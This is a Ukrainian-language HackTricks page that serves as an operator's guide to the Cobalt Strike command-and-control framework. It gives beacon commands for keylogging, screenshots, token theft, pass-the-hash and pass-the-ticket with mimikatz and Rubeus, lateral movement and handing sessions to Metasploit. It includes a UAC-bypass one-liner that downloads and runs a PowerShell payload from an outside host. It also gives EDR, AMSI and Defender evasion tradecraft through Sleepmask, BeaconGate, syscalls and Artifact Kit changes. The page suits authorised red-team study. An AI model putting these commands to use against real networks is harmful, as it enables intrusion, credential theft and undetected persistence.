# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Слухачі

### <span class="translation-source-anchor" id="c2-listeners"></span>C2-слухачі

`Cobalt Strike -> Listeners -> Add/Edit` далі можна вибрати, де слухати, який тип beacon використовувати (http, dns, smb...) тощо.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Peer2Peer-слухачі

Beacon-и цих слухачів не повинні безпосередньо взаємодіяти з C2, вони можуть зв’язуватися з ним через інші beacon-и.

`Cobalt Strike -> Listeners -> Add/Edit` далі потрібно вибрати TCP- або SMB-beacon-и

* **TCP-beacon встановить слухач на вибраному порту**. Щоб під’єднатися до TCP-beacon, виконайте команду `connect <ip> <port>` з іншого beacon-а
* **SMB-beacon слухатиме в іменованому каналі з вибраною назвою**. Щоб під’єднатися до SMB-beacon, потрібно скористатися командою `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Створення й розміщення корисного навантаження

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Створення корисного навантаження у файлах

`Attacks -> Packages ->`

* **`HTMLApplication`** для файлів HTA
* **`MS Office Macro`** для документа Office з макросом
* **`Windows Executable`** для .exe, .dll або службового .exe
* **`Windows Executable (S)`** для **stageless** .exe, .dll або службового .exe (stageless краще за staged, менше IoC)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Створення й розміщення корисного навантаження

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Ця опція створить скрипт/виконуваний файл для завантаження beacon-а з Cobalt Strike у таких форматах, як bitsadmin, exe, powershell і python

#### <span class="translation-source-anchor" id="host-payloads"></span>Розміщення корисного навантаження

Якщо у вас уже є файл, який потрібно розмістити на вебсервері, перейдіть до `Attacks -> Web Drive-by -> Host File` і виберіть файл для розміщення та конфігурацію вебсервера.

### <span class="translation-source-anchor" id="beacon-options"></span>Параметри Beacon-а

<details>
<summary>Параметри й команди Beacon-а</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Кастомні імпланти / Linux Beacon

- Кастомному агенту достатньо підтримувати HTTP/S-протокол Cobalt Strike Team Server (профіль malleable C2 за замовчуванням), щоб реєструватися, виходити на зв’язок і отримувати завдання. Реалізуйте ті самі URI/заголовки/криптографію метаданих, визначені в профілі, щоб повторно використовувати інтерфейс Cobalt Strike для постановки завдань і отримання результатів.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor Script (наприклад, `CustomBeacon.cna`) може обгорнути генерацію корисного навантаження для Beacon не під Windows, щоб оператори могли вибрати listener і створювати ELF-корисні навантаження безпосередньо з графічного інтерфейсу.
- Приклади обробників завдань Linux, доступних через Team Server: `sleep`, `cd`, `pwd`, `shell` (виконання довільних команд), `ls`, `upload`, `download` і `exit`. Вони відповідають ID завдань, які очікує Team Server, і мають бути реалізовані на стороні сервера, щоб повертати результати в належному форматі.
- Підтримку BOF у Linux можна додати, завантажуючи Beacon Object Files у процес за допомогою [ELFLoader від TrustedSec](https://github.com/trustedsec/ELFLoader) (також підтримує BOF у стилі Outflank), що дає змогу запускати модульну постексплуатацію в контексті/з привілеями імпланта без створення нових процесів.<sup>[[2]](#references)[[3]](#references)</sup>
  Відомості про формати завантажувача Linux і обмеження меж процесів, а також приклад постановки завдань BOF див. у розділі [Формати завантажувачів Linux BOF і межі процесів](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Вбудуйте обробник SOCKS у кастомний Beacon, щоб зберегти можливість півотингу на рівні Windows Beacon: коли оператор запускає `socks <port>`, імплант має відкрити локальний проксі для маршрутизації інструментів оператора через скомпрометований хост Linux до внутрішніх мереж.

## <span class="translation-source-anchor" id="opsec"></span>Операційна безпека

### Execute-Assembly

Команда **`execute-assembly`** використовує **жертвений процес**, застосовуючи віддалене впровадження в процес для виконання вказаної програми. Це дуже помітна операція, оскільки для впровадження в процес використовуються певні API Windows, які перевіряють усі EDR. Однак є спеціальні інструменти, які можна використовувати для завантаження чогось у той самий процес:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- У Cobalt Strike також можна використовувати BOF (Beacon Object Files): [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Скрипт Aggressor `https://github.com/outflanknl/HelpColor` створить у Cobalt Strike команду `helpx`, яка додасть до команд кольори, що вказують, чи є вони BOF (зелений), чи використовують Frok&Run (жовтий) тощо, або ж належать до ProcessExecution, injection чи подібних операцій (червоний). Це допомагає визначити, які команди є більш прихованими.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Сучасне поствиконання в процесі

У новіших версіях додано дві альтернативи на випадок, коли класичний COFF BOF має надто багато обмежень:

- **Beacon Interpreter** компілює C-код на Team Server у проміжний байткод і виконує його у вбудованій у Beacon віртуальній машині. Байткод залишається даними, а не нативним виконуваним кодом, тож це дає змогу уникнути додаткового виділення виконуваної пам’яті та переходу прав доступу з RW на RX, які зазвичай потрібні для завантаження BOF. Скрипти можуть імпортувати Beacon API та оголошувати прототипи Dynamic Function Resolution (DFR) у стилі BOF.
- **BOF-PE** завантажує повний EXE або DLL у поточний Beacon. Цей формат підтримує звичайні імпорти PE, обробку винятків, розширені можливості C++ і зовнішні бібліотеки, зберігаючи доступ до Beacon API. Він потребує більше ресурсів, ніж невеликий COFF BOF, тому вибирайте його лише тоді, коли додаткове середовище виконання є корисним.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Ці механізми зменшують сигнали, пов’язані із завантажувачем, але не телеметрію, яку генерують дії скрипту або виклики Windows API.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Дійте як користувач

Можна перевірити такі події, як `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`: 

- Security EID 4624 — перевірте всі інтерактивні входи в систему, щоб визначити звичайні години роботи.
- System EID 12,13 — перевірте частоту вимкнень, запусків і переходів у режим сну.
- Security EID 4624/4625 — перевірте вхідні успішні та невдалі спроби NTLM.
- Security EID 4648 — ця подія створюється, коли для входу в систему використовуються облікові дані у відкритому тексті. Якщо її згенерував процес, бінарний файл потенційно містить облікові дані у відкритому тексті в конфігураційному файлі або в коді.

Під час використання `jump` у Cobalt Strike краще застосовувати метод `wmi_msbuild`, щоб новий процес виглядав легітимнішим.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Використовуйте облікові записи комп’ютерів

Захисники часто перевіряють підозрілу поведінку, спричинену користувачами, і **виключають з моніторингу службові облікові записи й облікові записи комп’ютерів, як-от `*$`**. Ці облікові записи можна використовувати для горизонтального переміщення або підвищення привілеїв.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Використовуйте безстадійні payload-и

Безстадійні payload-и створюють менше шуму, ніж payload-и зі стадіями, оскільки їм не потрібно завантажувати другу стадію із сервера C2. Це означає, що після початкового з’єднання вони не генерують мережевого трафіку, тож мережевим засобам захисту складніше їх виявити.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Токени та сховище токенів

Будьте обережні під час викрадення або створення токенів, оскільки EDR може перераховувати токени потоків і виявити **токен іншого користувача** або навіть SYSTEM усередині процесу.

Це дає змогу зберігати токени **для кожного beacon окремо**, тож не потрібно знову й знову викрадати той самий токен. Це корисно для горизонтального переміщення або коли потрібно кілька разів використати викрадений токен:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Під час горизонтального переміщення зазвичай краще **викрасти токен, ніж створювати новий** або виконувати атаку pass the hash.

### <span class="translation-source-anchor" id="guardrails"></span>Захисні обмеження

У Cobalt Strike є функція **Guardrails**, яка допомагає запобігти використанню певних команд або дій, які можуть бути виявлені захисниками. Guardrails можна налаштувати на блокування конкретних команд, як-от `make_token`, `jump`, `remote-exec` та інших, які зазвичай використовуються для горизонтального переміщення або підвищення привілеїв.

Крім того, у репозиторії [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) також є деякі перевірки та ідеї, які варто розглянути перед виконанням payload-а.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Шифрування квитків

В AD звертайте увагу на шифрування квитків. За замовчуванням деякі інструменти використовують для квитків Kerberos шифрування RC4, яке менш безпечне, ніж AES. У сучасних середовищах за замовчуванням використовується AES. Захисники, які відстежують слабкі алгоритми шифрування, можуть це виявити.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Уникайте стандартних значень

У Cobalt Strike за замовчуванням SMB-канали мають назви `msagent_####` і `"status_####`. Змініть ці назви. Перевірити назви наявних каналів у Cobalt Strike можна командою: `ls \\.\pipe\`

Крім того, під час SSH-сеансів створюється канал із назвою `\\.\pipe\postex_ssh_####`. Змініть його командою `set ssh_pipename "<new_name>";`.

Також під час експлуатації через post-ex канали `\\.\pipe\postex_####` можна змінити командою `set pipename "<new_name>"`.

У профілях Cobalt Strike можна також змінити такі параметри:

- Не використовувати `rwx`
- Поведінку ін’єкції в процес (які API використовуватимуться) у блоці `process-inject {...}`
- Роботу «fork and run» у блоці `post-ex {…}`
- Час сну
- Максимальний розмір бінарних файлів, які завантажуються в пам’ять
- Відбиток пам’яті та вміст DLL за допомогою блоку `stage {...}`
- Мережевий трафік

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask і BeaconGate

Sleepmask перетворює Beacon і відстежувані ним виділення пам’яті в купі, поки він неактивний, а потім відновлює їх для виконання завдань. У поточних випусках за замовчуванням використовується ухильний режим, але користувацькі BOF Sleepmask залишаються корисними, коли вимоги до макета пам’яті, виділення пам’яті або стека викликів відрізняються. Починаючи з версії 4.13, Sleepmask за замовчуванням також підробляє адресу повернення для API, що проксируються через BeaconGate.<sup>[[8]](#references)</sup>

**BeaconGate** розширює цей підхід за межі `Sleep`: вибрані виклики WinAPI представляються структурами `FUNCTION_CALL` і передаються BOF Sleepmask, який може маскувати Beacon під час виконання виклику. У профілі можна задати групу (`Comms`, `Core`, `Cleanup` або `All`) або лише окремі API:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Для API, зазначеного в `beacon_gate`, цей механізм має пріоритет над `syscall_method`; API, яких у списку немає, усе одно можуть використовувати налаштований метод syscall. `beacon_gate disable` і `beacon_gate enable` вмикають і вимикають функцію під час виконання. Не вмикайте `All` наосліп: команди на кшталт `ps` багаторазово викликають `OpenProcess`/`CloseHandle` і можуть спричинити різке зростання навантаження на CPU, коли кожен виклик маскує та знімає маскування з Beacon. Sleepmask-VS надає змодельований стан Beacon/Sleepmask для налагодження власних механізмів без їх постійного тестування через активний імплант.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Шумні ін’єкції в процеси

Ін’єкція коду в процес зазвичай створює багато шуму, оскільки **звичайні процеси зазвичай не виконують таких дій, а способи зробити це дуже обмежені**. Тому її можуть виявити системи виявлення на основі поведінки. Крім того, її також можуть виявити EDR, скануючи мережу на наявність **потоків із кодом, якого немає на диску** (хоча це поширене явище для процесів на кшталт браузерів, які використовують JIT). Приклад: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | зв’язки PID і PPID

Під час запуску нового процесу важливо **зберігати звичайний зв’язок «батьківський процес — дочірній процес»** між процесами, щоб уникнути виявлення. Якщо svchost.exec запускає iexplorer.exe, це виглядатиме підозріло, оскільки svchost.exe у звичайному середовищі Windows не є батьківським процесом iexplorer.exe.

За замовчуванням, коли в Cobalt Strike запускається новий beacon, створюється процес із використанням **`rundll32.exe`**, щоб запустити новий listener. Це не дуже прихований спосіб, і EDR легко можуть його виявити. Крім того, `rundll32.exe` запускається без аргументів, що робить його ще підозрілішим.

За допомогою наведеної нижче команди Cobalt Strike можна вказати інший процес для запуску нового beacon, щоб його було складніше виявити:

```bash
spawnto x86 svchost.exe
```

Також можна змінити цей параметр **`spawnto_x86` і `spawnto_x64`** у профілі.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Проксіювання трафіку атакувальника

Іноді атакувальникам потрібно мати змогу запускати інструменти локально, навіть на машинах із Linux, і спрямовувати трафік жертв до інструмента (наприклад, для ретрансляції NTLM).

Крім того, іноді для атаки pass-the-hash або pass-the-ticket атакувальнику непомітніше **локально додати цей хеш або квиток до власного процесу LSASS**, а потім переміститися звідти, замість того щоб змінювати процес LSASS на машині жертви.

Однак потрібно **бути обережними зі згенерованим трафіком**, оскільки з процесу вашого бекдора може надсилатися нетиповий трафік (Kerberos?). Для цього можна переміститися до процесу браузера (хоча вас можуть викрити за ін’єкцію у процес, тож подумайте, як зробити це непомітно).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Уникнення антивірусів

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Обхід AV/AMSI/ETW

Перегляньте сторінку:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Зазвичай у `/opt/cobaltstrike/artifact-kit` можна знайти код і попередньо скомпільовані шаблони (у `/src-common`) корисного навантаження, які Cobalt Strike використовуватиме для генерування бінарних маяків.

За допомогою [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) зі згенерованим бекдором (або просто зі скомпільованим шаблоном) можна знайти, що саме змушує Defender спрацьовувати. Зазвичай це рядок. Тому достатньо змінити код, який генерує бекдор, щоб цей рядок не з’являвся в кінцевому бінарному файлі.

Після зміни коду просто запустіть `./build.sh` з того самого каталогу та скопіюйте папку `dist-pipe/` у клієнт Windows за адресою `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Не забудьте завантажити агресивний скрипт `dist-pipe\artifact.cna`, щоб вказати Cobalt Strike використовувати потрібні нам ресурси з диска, а не завантажені.

#### <span class="translation-source-anchor" id="resource-kit"></span>Набір ресурсів

Папка ResourceKit містить шаблони для скриптових payload’ів Cobalt Strike, зокрема PowerShell, VBA та HTA.

За допомогою [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) і цих шаблонів можна з’ясувати, що саме не подобається Defender (у цьому випадку AMSI), і змінити це:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Змінивши виявлені рядки, можна створити шаблон, який не буде виявлено.

Не забудьте завантажити агресивний скрипт `ResourceKit\resources.cna`, щоб вказати Cobalt Strike використовувати потрібні нам ресурси з диска, а не завантажені ресурси.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Перехоплення функцій | Системні виклики

Перехоплення функцій — дуже поширений метод, який EDR використовують для виявлення зловмисної активності. Cobalt Strike дає змогу обходити ці перехоплення, використовуючи **системні виклики** замість стандартних викликів Windows API за допомогою конфігурації **`None`**, використовуючи версію функції `Nt*` із параметром **`Direct`** або просто перескакуючи через функцію `Nt*` за допомогою параметра **`Indirect`** у профілі malleable. Залежно від системи, один варіант може бути непомітнішим за інший.

Це можна налаштувати в профілі або за допомогою команди **`syscall-method`**.

 Однак це також може бути помітно.

Один із варіантів, які надає Cobalt Strike для обходу перехоплень функцій, — видалити їх за допомогою: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Також можна перевірити, які функції перехоплюються, за допомогою [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) або [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Різні команди Cobalt Strike</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Cobalt Strike Linux Beacon (PoC користувацького імпланта)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [ELFLoader і Linux BOF від TrustedSec](https://github.com/trustedsec/ELFLoader)
- [3] [Шаблон nix BOF від Outflank](https://github.com/outflanknl/nix_bof_template)
- [4] [Аналіз Unit42 шифрування метаданих Cobalt Strike](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Щоденник SANS ISC про трафік Cobalt Strike](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [CobaltStrikeParser від SentinelOne](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: загублені в перекладі](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: крізь BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
